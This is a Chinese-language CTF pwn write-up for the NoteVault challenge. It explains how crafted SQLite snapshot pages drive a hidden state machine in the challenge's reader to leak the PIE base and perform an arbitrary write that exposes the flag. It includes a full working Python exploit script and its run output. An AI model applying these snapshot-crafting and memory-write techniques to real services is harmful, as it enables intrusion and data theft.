---
title: "NoteVault (NV-SQL 1.3.0 Portable Reader)"
ctf: "CCB XCTF"
date: 2026-12-27
category: pwn
difficulty: hard
points: N/A
flag_format: "flag{...}"
author: ""
---

# NoteVault（NV-SQL 1.3.0 Portable Reader）

## 最终结果

```text
flag{脱敏}
```

## 摘要

题目靶场是 `http://脱敏.ccb.xctf.org.cn:80`，一个 NoteVault 1.3.0 团队笔记站。站点提供 `/api/v1/workspace/portable` 下载 Portable Reader `noted`（静态 PIE，x86-64，SQLite 3.37.2 + FTS5），上传接口 `/api/v1/workspace/import`（`repair=1`）会把快照交给 `noted --serve` 的 `REPAIR_PREVIEW`，`/api/v1/workspace/import/complete` 对同一 session 的进程发 `REPAIR_COMMIT`。两个请求之间是同一个 `noted` 进程：状态机、ASLR 基址、getrandom 种子都在进程里保持。

`noted` 注册了一个自定义 sqlite3 VFS（xRead / xWrite / xFetch）和一个 16 槽自定义 pcache。VFS 里藏了一条 5 状态的状态机：

1. `0 -> 1`：INSERT 触发 page 2 balance 时，写路径检查 page 2 的 `nCell/nFree/usableSize/pageSize`，再检查 `aData(page2)+0x1000` 正好是 pcache 里 key==3 槽的 pBuf，且首字为 `ff ff`；清零后检查 `BE16@+2 == A` 后置 state=1。
2. `1 -> 2`：读页 A（`BE32@0 == B`、`BE32@4 == fnv_pair(h,A)`）。
3. `2 -> 3`：读页 B（`BE32@0 == C`、`BE32@4 == fnv_pair(h,B)`）。
4. `3 -> 4`：读页 C（`BE32@0 == D`、`BE32@4 == fnv_pair(h,C)`、`BE16@8 == dx <= 0x48`）。该分支先把 `pageC+0xa` 的 0x40 字节拷到全局 `0x1e28e0`，再把 `0x1e28e0` 起 `dx` 字节拷回 `pageC+0x80`。main 启动时把 `[0x1e4e80]`（flag 页指针，按大端存储）原样写到 `0x1e2920`，于是 `dx=0x48` 时第 `0x40..0x47` 字节（即 8 字节指针 `base+0x1e3e60`）被拷进 `pageC+0xc0`，页码页的 4084 字节数据随 PREVIEW 响应回包，PIE 基址泄露。
5. `4 -> 5`：读页 D（`BE32@0 == E`、`BE32@4 == fnv(h,D)`），`BE64@8` 作为目标地址 V，把 `pageD+0x10` 的 32 字节写到 V（任意写）。随后 `0x14360` 用静态密钥 K1 解密 `/app/flag` 的密封块、再用 K2 重新密封到 `0x1e3e60`，state=5。
6. state=5 时读页 E 直接返回 `0x1e3e60` 的页内容（4 字节 0 + 密封块）。

利用拆成两步：第一步上传只走到 state 4 的快照（正文 4 个溢出页），把 `base+0x1e3e60` 从响应里读出来；第二步同一个 session 上传 exploit 快照（正文 6 个溢出页），page D 的 V 取 `leaked+0x1000 = base+0x1e4e60`，32 字节写把 `getrandom` 种子清零，`0x14610` 用 K2 重封装 flag，page E 把密封页交出来。种子里只剩 `g80 = base+0x1e3e60`（已泄露），从密封块头的 magic 就能恢复 `rbx` 并推出 K2，FNV32 校验通过后解出 flag。

## 一、站点与上传流程

- `POST /api/v1/workspace/import`，multipart：`snapshot=<file>`、`repair=1`；响应 `{"ok":true,"phase":"inspect","preview":{"body_b64":...,"id":1,"title":...,"type":"PREVIEW"},"repaired":true,"session":"..."}`。
- `POST /api/v1/workspace/import/complete`，multipart：`snapshot=<file>`、`session=...`；响应 `{"ok":true,"phase":"complete","preview":{...},"repaired":true}`。
- 失败统一 422 `{"error":"snapshot validation failed"}`，不透出 `noted` 的错误文本。
- 每个请求的 `noted` 由站点以 `--serve` 启动并读 tab 分隔命令（`REPAIR_PREVIEW\t<path>`、`REPAIR_COMMIT\t<path>`，其余参数 base64）。同一 session 的两个请求用同一个 `noted` 进程；`diag2`（state 触发到 1）inspect 后再 complete 一个正常快照会失败，说明 state 在进程内保留。
- 站点有速率限制（返回 `{"error":"rate limited","retry_after":N,"strikes":1}`），脚本按请求间隔发送。

## 二、NVDB 快照格式与校验

`noted` 打开数据库前设置 `PRAGMA cache_size=16; journal_mode=OFF; mmap_size=0`。`REPAIR_PREVIEW`（`0x12d10`）流程：

1. `0x12650` 校验 schema：`SELECT type,name,rootpage FROM sqlite_schema`，只允许 `type='table'` 且 `name` 为 `notes` 或 `notes_fts`/`notes_fts_*`；`notes.rootpage != 0`；再 `PRAGMA table_xinfo(notes)` 要求正好三列 `id INTEGER、title TEXT、body BLOB`，`hidden=0`。
2. `h = FNV1a32(be32(schema_version)||be32(user_version)||be32(application_id))`，存 `[0x1e3a28]`。
3. 魔数页码：`A=16+(h&0xf)`、`B=32+((h>>4)&0xf)`、`C=48+((h>>8)&0xf)`、`D=64+((h>>12)&0xf)`、`E=512+(h&0x1ff)`。
4. `SELECT substr(body,1,4092) FROM notes WHERE id=1;`（错误被忽略）。
5. `INSERT INTO notes(title,body) VALUES('repair-marker','repair-marker');`（出错中止）。
6. 内部 `PREVIEW`：`SELECT id,title,body FROM notes WHERE id=1;` 输出 `PREVIEW\t%lld\t%b64(title)\t%b64(body)`。

`REPAIR_COMMIT`（`0x1054d`）：state 必须为 0 或 4，然后同样校验 schema 并 `PREVIEW`。

快照头：page size 4096，header byte 20 置 8（usable=4088），page1 的 cell content start（文件偏移 105）置 4088，header 偏移 28 的页数要等于实际页数。

测试快照用 `S=1, U=1754966282, AP=1026616948`，`h = 0x61596000`，恰好 `A=16, B=32, C=48, D=70, E=512`。

`fnv_pair(h, page) = FNV1a32(be32(h) || be32(page))`：
`fnv_pair(h,16)=0x196aca07`，`fnv_pair(h,32)=0xe96a7e77`，`fnv_pair(h,48)=0xf96a97a7`，`fnv_pair(h,70)=0x476b1271`。

## 三、状态 0→1 触发条件

写路径 `0x329f0` 在 page 2 上检查（`0x33070`）：

- `pgno==2`、leaf table（type 0x0d）、`nCell==3`、`nFree <= 0x1c`、`usableSize==0xff8`、`pageSize==0x1000`；
- `aData(page2)+0x1000` 等于 pcache 某槽的 pBuf 且该槽 key==3（也就是紧随 page 2 槽之后的 page 3 槽）；该地址首 word 为 `ff ff`，代码把它清零；
- `0x10cf0` 再检查槽 key==3、pBuf 匹配、`[rdi]==0`、`[rdi+1]==0`、`BE16@+2 == A`，成立后 `state=1`。

触发前的 `substr(body,1,4092)` 会先读 page 2 和 page 3（page 3 的溢出指针此时是 `ff ff 00 10`，下一页号 `0xffff0010` 越界，子查询报错被忽略），保证 page 2、page 3 在 pcache 里相邻。page 3 首字节为 `ff ff 00 10`；触发清零前 2 字节后变成 `00 00 00 10`，下一页号成为 16（=A），状态机从 A 继续。

要同时满足 `nCell==3` 和 `nFree<=0x1c`，page 2 的行 1 cell 必须几乎占满页：标题 4030 字节、正文长度取 `P - nLocal` 精确为 4084 的整数倍，`nLocal` 固定 4040。阶段一用正文 16339 字节（`nPayload=20376`，4 个溢出页）；阶段二用正文 24507 字节（`nPayload=28544`，6 个溢出页）。page 2 cell0 的溢出指针（`payload_off+nLocal`）改成 3。

## 四、阶段一：泄露 PIE 基址

- 阶段一快照（`build_leak_snapshot`）：正文 16339 字节，溢出链为 page 3 → A(16) → B(32) → C(48)，恰好 4 个溢出页（4×4084=16336）。
- `INSERT` 触发 state=1 后，`PREVIEW` 读 page 3（cache 中已被清零前 2 字节，next=16）→ A：`BE32@0=32`、`BE32@4=fnv_pair(h,16)`，state=2；→ B：`BE32@0=48`、`BE32@4=fnv_pair(h,32)`，state=3；→ C：`BE32@0=70`、`BE32@4=fnv_pair(h,48)`、`BE16@8=0x0048`（`dx=0x48`），进入状态 3 分支：
  - `pageC+0xa` 起 0x40 字节 → `0x1e28e0`；
  - `0x1e28e0` 起 0x48 字节 → `pageC+0x80`。其中 `0x1e28e0+0x40 = 0x1e2920`，是 main 写入的 `[0x1e4e80]` 原值（大端存储的 `base+0x1e3e60`），于是 `pageC+0xc0` 出现 8 字节指针；
  - state=4，此时 4 个溢出页数据量刚好用完，不会再读 page D。
- 响应 `preview.body_b64` 解出 16339 字节正文：本地部分 3 字节（`nLocal-(header+title)=4040-7-4030`），然后 4 个溢出页各 4084 字节。指针位于正文偏移 `3 + 3*4084 + (0xc0-4) = 12443`，大端读出即 `leaked = base + 0x1e3e60`。
- 这次实测泄露 `leaked = 0x7fa372ec8e60`，`base = leaked - 0x1e3e60 = 0x7fa372ce5000`（页对齐，验证通过）。

## 五、阶段二：任意写清零种子 + 取 flag 页

同一个 session 的 `REPAIR_COMMIT`，state 为 4，魔数（h、A..E）沿用阶段一；提交的第二份快照正文 24507 字节（`nPayload=28544`、`nLocal=4040`，6 个溢出页 page 3→16→32→48→70→512）。page 3 直接写 `00 00 00 10`（不需要再触发）。

- `validate_schema` 通过后，`PREVIEW` 依次读 page 3、16、32、48，state 保持 4；
- 读 page 70（D）进入状态 4 分支：`BE32@0=512`、`BE32@4=0x476b1271`、`BE64@8 = V = leaked+0x1000 = base+0x1e4e60`；`pageD+0x10` 的 32 字节（全 0）写到 V，正好清零 `0x1e4e60..0x1e4e7f` 的 32 字节 getrandom 种子；
- 触发 `0x14610`：`rbx = BE64([0x1e4e80])`（大端指针 `base+0x1e3e60`，写入种子窗口不覆盖它）；`rbp = h ^ (h<<32) ^ 0x4e5646534e415032`；`seed1 = rol(rbx,17) ^ rbp`（种子已 0）；`A1 = prng(K1, seed1)`；`seed2 = rbp ^ ror(rbx,23) ^ 0xa5c39e71d36b4c21`；`A2 = prng(K1, seed2)`；`K2 = A1_be || A2_be`。先 `K1` 解 `/app/flag` 密封块，再用 K2 密封到 `0x1e3e64`，`magic = rol(rbx,13) ^ (h<<32) ^ 0x6e76666461746132`；
- state=5 后继续溢出链，读 page 512（E）：VFS 返回 `0x1e3e60` 的 4096 字节，page 512 的数据是 `[4 字节 0][密封块]`，正文最后 4084 字节就是从 `0x1e3e64` 起的密封块；响应 `body_b64` 解出后可直接解析。
- 解密：密封块 `[magic:8][len:4][FNV32(pt):4][ct]`，keystream 第 i 块 `bswap64(prng(K2, magic ^ (i>>3)))`，与 ct 异或得明文，FNV32 校验一致。`K1 = 945594db8fa772cece87badde97b5738`。

`0x10db0` 的 prng 是 28 轮 dword 混合，先用 `K1` 做 28 轮 key schedule 生成 `buf[28]`，再用 `seed` 低/高 32 位做 28 轮状态推进，输出 `(eax<<32)|esi`；`0x14200` 是 8 字节一块的流异或，块种子 `magic ^ (i>>3)`。

实测：`leaked = 0x7fa372ec8e60`，`V = 0x7fa372ec9e60`，密封块 `len=38`、`fnv=0x12ee8c94`，解密结果为 `flag{脱敏}`，FNV32 校验 `0x12ee8c94` 一致。

## 六、完整利用脚本

脚本同时保存在同目录的 [`NoteVault_exp.py`](NoteVault_exp.py)。用法：`python NoteVault_exp.py http://脱敏.ccb.xctf.org.cn:80`。

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
NoteVault (CCB XCTF) exploit

用法:
    python NoteVault_exp.py <BASE_URL>

流程:
    1) 构造 leak 快照 (REPAIR_PREVIEW 阶段):
       notes 表 root page 2 的三条记录满足 VFS 写路径的 0->1 触发条件；
       正文恰好占 4 个溢出页(page 3 -> A=16 -> B=32 -> C=48)，state 在读到
       page C 时从 3 走到 4。状态 3 分支把 0x1e2920 中的 flag 页指针
       (base+0x1e3e60) 拷进 page C 的 0x1c0 处，随 PREVIEW 响应泄露。
    2) 从响应 body 的固定偏移读出 leaked = base+0x1e3e60。
    3) 构造 exploit 快照 (REPAIR_COMMIT 阶段，同一 noted 进程、state=4):
       page D=70 的 V=leaked+0x1000 = base+0x1e4e60，状态 4 分支执行
       32 字节写，把 getrandom 的种子清零；随后 0x14610 用 K2 重新封装
       /app/flag 到 0x1e3e60，state -> 5，page E=512 返回该页。
    4) 用 K1 + 泄露到的 base 恢复 K2，解密 flag 页并校验 FNV32。
"""
import os
import sys
import json
import struct
import sqlite3
import base64
import tempfile
import urllib.request
import uuid

PAGE = 4096
USABLE = 4088
# 头部三元组 (schema_version, user_version, application_id) 使 h = 0x61596000，
# 于是 A=16 B=32 C=48 D=70 E=512 (h & 0xfff == 0)
S, U, AP = 1, 1754966282, 1026616948
H_EXPECT = 0x61596000
K1 = bytes.fromhex("945594db8fa772cece87badde97b5738")

MASK64 = (1 << 64) - 1
MASK32 = (1 << 32) - 1


def bswap64(x):
    return int.from_bytes(x.to_bytes(8, "little"), "big")


def rol64(x, n):
    return ((x << n) | (x >> (64 - n))) & MASK64


def ror64(x, n):
    return ((x >> n) | (x << (64 - n))) & MASK64


def rol32(x, n):
    return ((x << n) | (x >> (32 - n))) & MASK32


def ror32(x, n):
    return ((x >> n) | (x << (32 - n))) & MASK32


def fnv1a32(data):
    h = 0x811C9DC5
    for b in data:
        h = ((h ^ b) * 0x01000193) & MASK32
    return h


def fnv_pair(h, page):
    return fnv1a32((h & 0xFFFFFFFF).to_bytes(4, "big") + (page & 0xFFFFFFFF).to_bytes(4, "big"))


def prng(key16, seed):
    k0 = bswap64(int.from_bytes(key16[0:8], "little"))
    k1 = bswap64(int.from_bytes(key16[8:16], "little"))
    s = 0x4E5641554C545631
    buf = [0] * 28
    for i in range(28):
        s = (s ^ ((s << 13) & MASK64)) & MASK64
        s = (s ^ (s >> 7)) & MASK64
        s = (s ^ ((s << 17) & MASK64)) & MASK64
        x = rol64((k0 + k1 + s) & MASK64, 9)
        k0 = ((k0 >> 23) ^ x) & MASK64
        k1 = (k1 ^ k0) & MASK64
        k1 = (rol64(k1, 17) + 0x6D5A56E1) & MASK64
        buf[i] = ((k0 >> 32) ^ (k0 & MASK32) ^ (k1 & MASK32)) & MASK32
    eax = seed & MASK32
    esi = (seed >> 32) & MASK32
    for i in range(28):
        edx = buf[i]
        ecx = ((eax >> 13) ^ esi) & MASK32
        edx = (edx ^ eax) & MASK32
        edx = (edx * 0x6D5A56E1) & MASK32
        esi = edx
        edx = (edx + 0x27D4EB2F) & MASK32
        esi = rol32(esi, 7)
        edx = ror32(edx, 11)
        ecx = (ecx ^ esi) & MASK32
        esi = eax
        edx = (edx ^ ecx) & MASK32
        eax = (edx ^ 0xA5C39E71) & MASK32
    return ((eax << 32) | esi) & MASK64


def stream_xor(key16, seed, data):
    out = bytearray()
    ks = 0
    for i, b in enumerate(data):
        if i % 8 == 0:
            ks = bswap64(prng(key16, (i >> 3) ^ seed))
        out.append(b ^ ((ks >> (8 * (i % 8))) & 0xFF))
    return bytes(out)


def rv(buf, o):
    v = 0
    for k in range(9):
        c = buf[o + k]
        v = (v << 7) | (c & 0x7F)
        if c < 0x80:
            return v, o + k + 1
    raise ValueError("varint")


def make_base_db(path, body_len):
    """建一个 notes/notes_fts 的 NVDB 基底；body_len 控制溢出页数量。"""
    if os.path.exists(path):
        os.remove(path)
    c = sqlite3.connect(path)
    c.execute("PRAGMA page_size=4096")
    c.execute("PRAGMA auto_vacuum=0")
    c.execute("VACUUM")
    c.close()
    d = bytearray(open(path, "rb").read())
    d[20] = 8  # reserved = 8 -> usableSize = 4088
    struct.pack_into(">H", d, 105, USABLE)  # page1 cell content start
    open(path, "wb").write(d)

    c = sqlite3.connect(path)
    c.executescript(
        """
        CREATE TABLE notes(id INTEGER PRIMARY KEY, title TEXT NOT NULL, body BLOB NOT NULL);
        CREATE VIRTUAL TABLE notes_fts USING fts5(title, body);
        """
    )
    title = "A" * 4030
    body = b"B" * body_len
    c.execute("INSERT INTO notes(id,title,body) VALUES(?,?,?)", (1, title, body))
    c.execute("INSERT INTO notes(id,title,body) VALUES(?,?,?)", (2, "", b""))
    c.execute("INSERT INTO notes(id,title,body) VALUES(?,?,?)", (3, "", b""))
    c.execute("PRAGMA user_version=%d" % U)
    c.execute("PRAGMA application_id=%d" % AP)
    c.execute("PRAGMA schema_version=%d" % S)
    c.commit()
    c.close()

    d = bytearray(open(path, "rb").read())
    s = struct.unpack(">I", d[40:44])[0]
    u = struct.unpack(">I", d[60:64])[0]
    ap = struct.unpack(">I", d[68:72])[0]
    h = fnv1a32(s.to_bytes(4, "big") + u.to_bytes(4, "big") + ap.to_bytes(4, "big"))
    assert h == H_EXPECT, "unexpected header hash %#x" % h
    return d, h


def patch_overflow_ptr(d, nPayload, nLocal):
    p2off = PAGE
    p2 = d[p2off:p2off + PAGE]
    assert p2[0] == 0x0D
    cp = struct.unpack(">H", p2[8:10])[0]
    pv, o = rv(p2, cp)
    rid, o2 = rv(p2, o)
    assert pv == nPayload and rid == 1
    struct.pack_into(">I", p2, o2 + nLocal, 3)  # 溢出页 1 -> page 3
    d[p2off:p2off + PAGE] = p2
    return o2 - (cp)


def putpage(d, n, content):
    off = (n - 1) * PAGE
    if len(d) < off + PAGE:
        d.extend(b"\x00" * (off + PAGE - len(d)))
    assert len(content) <= PAGE
    d[off:off + PAGE] = content + b"\x00" * (PAGE - len(content))


def build_leak_snapshot(path):
    """阶段一快照: 读到 page 48 后 state=3->4，并把 flag 页指针拷进 page 48。"""
    body_len = 16339  # 4 个溢出页: 3,16,32,48；nLocal=4040
    d, h = make_base_db(path, body_len)
    A = 16 + (h & 0xF)
    B = 32 + ((h >> 4) & 0xF)
    C = 48 + ((h >> 8) & 0xF)
    D = 64 + ((h >> 12) & 0xF)
    E = 512 + (h & 0x1FF)

    # 解析 page2 cell0，得到 nPayload/nLocal/header_len
    p2 = d[PAGE:PAGE * 2]
    cp = struct.unpack(">H", p2[8:10])[0]
    pv, o = rv(p2, cp)
    rid, o2 = rv(p2, o)
    hdr_len = pv - 4030 - body_len
    maxLeaf = USABLE - 35
    minLocal = ((USABLE - 12) * 32) // 255 - 23
    if pv <= maxLeaf:
        nLocal = pv
    else:
        nLocal = minLocal + (pv - minLocal) % (USABLE - 4)
        if nLocal > maxLeaf:
            nLocal = minLocal
    patch_overflow_ptr(d, pv, nLocal)

    putpage(d, 3, bytes([0xFF, 0xFF, 0x00, 0x10]))  # 触发时清零前 2 字节 -> next=16
    putpage(d, A, (B).to_bytes(4, "big") + fnv_pair(h, A).to_bytes(4, "big") + b"A" * (PAGE - 8))
    putpage(d, B, (C).to_bytes(4, "big") + fnv_pair(h, B).to_bytes(4, "big") + b"B" * (PAGE - 8))
    putpage(d, C, (D).to_bytes(4, "big") + fnv_pair(h, C).to_bytes(4, "big") + b"\x00\x48" + b"C" * (PAGE - 10))
    if len(d) < 513 * PAGE:
        d.extend(b"\x00" * (513 * PAGE - len(d)))
    struct.pack_into(">I", d, 28, 513)
    open(path, "wb").write(d)

    local_body = nLocal - (hdr_len + 4030)          # 正文在本地页里的字节数
    leak_off = local_body + 3 * (USABLE - 4) + 0xC0 - 4
    return {"h": h, "A": A, "B": B, "C": C, "D": D, "E": E, "nLocal": nLocal,
            "nPayload": pv, "leak_off": leak_off}


def build_exploit_snapshot(path, V):
    """阶段二快照: state=4 读 page D 触发 32 字节写 + seal，随后 page E 返回 flag 页。"""
    body_len = 24507  # 6 个溢出页: 3,16,32,48,70,512；nLocal=4040
    d, h = make_base_db(path, body_len)
    A = 16 + (h & 0xF)
    B = 32 + ((h >> 4) & 0xF)
    C = 48 + ((h >> 8) & 0xF)
    D = 64 + ((h >> 12) & 0xF)
    E = 512 + (h & 0x1FF)

    p2 = d[PAGE:PAGE * 2]
    cp = struct.unpack(">H", p2[8:10])[0]
    pv, o = rv(p2, cp)
    rid, o2 = rv(p2, o)
    maxLeaf = USABLE - 35
    minLocal = ((USABLE - 12) * 32) // 255 - 23
    if pv <= maxLeaf:
        nLocal = pv
    else:
        nLocal = minLocal + (pv - minLocal) % (USABLE - 4)
        if nLocal > maxLeaf:
            nLocal = minLocal
    patch_overflow_ptr(d, pv, nLocal)

    putpage(d, 3, (16).to_bytes(4, "big"))  # 无需触发，直接 next=16
    putpage(d, A, (B).to_bytes(4, "big") + fnv_pair(h, A).to_bytes(4, "big") + b"A" * (PAGE - 8))
    putpage(d, B, (C).to_bytes(4, "big") + fnv_pair(h, B).to_bytes(4, "big") + b"B" * (PAGE - 8))
    putpage(d, C, (D).to_bytes(4, "big") + fnv_pair(h, C).to_bytes(4, "big") + b"\x00\x00" + b"C" * (PAGE - 10))
    putpage(
        d,
        D,
        (E).to_bytes(4, "big") + fnv_pair(h, D).to_bytes(4, "big")
        + V.to_bytes(8, "big") + b"\x00" * 32 + b"D" * (PAGE - 48),
    )
    if len(d) < 513 * PAGE:
        d.extend(b"\x00" * (513 * PAGE - len(d)))
    struct.pack_into(">I", d, 28, 513)
    open(path, "wb").write(d)
    return {"h": h, "A": A, "B": B, "C": C, "D": D, "E": E, "V": V}


def post_multipart(url, fields, file_field, file_path, file_name):
    boundary = "----nv" + uuid.uuid4().hex
    parts = []
    for k, v in fields.items():
        parts.append(
            ("--%s\r\nContent-Disposition: form-data; name=\"%s\"\r\n\r\n%s\r\n" % (boundary, k, v)).encode()
        )
    data = open(file_path, "rb").read()
    parts.append(
        ("--%s\r\nContent-Disposition: form-data; name=\"%s\"; filename=\"%s\"\r\n"
         "Content-Type: application/octet-stream\r\n\r\n" % (boundary, file_field, file_name)).encode()
        + data + b"\r\n"
    )
    parts.append(("--%s--\r\n" % boundary).encode())
    body = b"".join(parts)
    req = urllib.request.Request(url, data=body, method="POST")
    req.add_header("Content-Type", "multipart/form-data; boundary=%s" % boundary)
    req.add_header("X-Llm-Id", "DeepSeek-Harness")
    with urllib.request.urlopen(req, timeout=120) as resp:
        raw = resp.read()
    try:
        return json.loads(raw.decode("utf-8", "replace"))
    except Exception:
        raise RuntimeError("non-json response: %r" % raw[:200])


def main():
    if len(sys.argv) < 2:
        print("usage: python NoteVault_exp.py <BASE_URL>")
        return 1
    base_url = sys.argv[1].rstrip("/")
    tmp = tempfile.mkdtemp(prefix="nv_")

    # ---------- 阶段一: 泄露 base ----------
    leak_path = os.path.join(tmp, "leak1.nvdb")
    info = build_leak_snapshot(leak_path)
    print("[*] leak snapshot built: h=%#x A=%d B=%d C=%d D=%d E=%d nPayload=%d nLocal=%d leak_off=%d"
          % (info["h"], info["A"], info["B"], info["C"], info["D"], info["E"],
             info["nPayload"], info["nLocal"], info["leak_off"]))

    resp = post_multipart(base_url + "/api/v1/workspace/import", {"repair": "1"},
                          "snapshot", leak_path, "leak1.nvdb")
    if not resp.get("ok"):
        print("[-] inspect failed:", resp)
        return 1
    session = resp["session"]
    body = base64.b64decode(resp["preview"]["body_b64"])
    assert len(body) == 16339, "unexpected preview body len %d" % len(body)
    off = info["leak_off"]
    leaked = int.from_bytes(body[off:off + 8], "big")
    assert leaked & 0xFFF == 0xE60, "leak sanity failed: %#x" % leaked
    base = leaked - 0x1E3E60
    print("[+] session=%s" % session)
    print("[+] leaked flag-page pointer = %#x -> PIE base = %#x" % (leaked, base))

    # ---------- 阶段二: 写种子并取 flag 页 ----------
    V = leaked + 0x1000  # base + 0x1e4e60 -> 清零 32 字节 getrandom 种子
    exp_path = os.path.join(tmp, "exploit2.nvdb")
    build_exploit_snapshot(exp_path, V)
    print("[*] exploit snapshot built: V=%#x" % V)

    resp2 = post_multipart(base_url + "/api/v1/workspace/import/complete",
                           {"session": session}, "snapshot", exp_path, "exploit2.nvdb")
    if not resp2.get("ok"):
        print("[-] complete failed:", resp2)
        return 1
    body2 = base64.b64decode(resp2["preview"]["body_b64"])
    h = info["h"]
    rbx = leaked  # seed 已被写 0；g80 = base+0x1e3e60；rbx = BE64(g80) = leaked
    exp_magic = (rol64(rbx, 13) ^ ((h << 32) & MASK64) ^ 0x6E76666461746132) & MASK64
    magic_bytes = exp_magic.to_bytes(8, "big")
    idx = body2.find(magic_bytes)
    if idx < 0:
        print("[-] sealed page not found, body len=%d tail=%s" % (len(body2), body2[-32:].hex()))
        print("    expected magic %#x" % exp_magic)
        return 1
    fp = body2[idx:]  # 密封块: [magic:8][len:4][fnv:4][ct]
    magic = int.from_bytes(fp[0:8], "big")
    ln = int.from_bytes(fp[8:12], "big")
    chk = int.from_bytes(fp[12:16], "big")
    assert magic == exp_magic, "magic mismatch: %#x vs %#x" % (magic, exp_magic)
    rbp = (h ^ (h << 32) ^ 0x4E5646534E415032) & MASK64
    seed1 = (rol64(rbx, 17) ^ rbp) & MASK64
    A1 = prng(K1, seed1)
    seed2 = (rbp ^ ror64(rbx, 23) ^ 0xA5C39E71D36B4C21) & MASK64
    A2 = prng(K1, seed2)
    K2 = A1.to_bytes(8, "big") + A2.to_bytes(8, "big")
    pt = stream_xor(K2, magic, fp[16:16 + ln])
    assert fnv1a32(pt) == chk, "flag fnv mismatch"
    try:
        flag = pt.decode()
    except Exception:
        flag = repr(pt)
    print("[+] sealed len=%d chk=%#x" % (ln, chk))
    print("flag:", flag)
    return 0


if __name__ == "__main__":
    sys.exit(main())
```

执行回显：

```text
[*] leak snapshot built: h=0x61596000 A=16 B=32 C=48 D=70 E=512 nPayload=20376 nLocal=4040 leak_off=12443
[+] session=lSshdv2Zm-V5T9PNBlZKaNFAbk36BDCu
[+] leaked flag-page pointer = 0x7fa372ec8e60 -> PIE base = 0x7fa372ce5000
[*] exploit snapshot built: V=0x7fa372ec9e60
[+] sealed len=38 chk=0x12ee8c94
flag: flag{脱敏}
```

## Flag

```text
flag{脱敏}
```
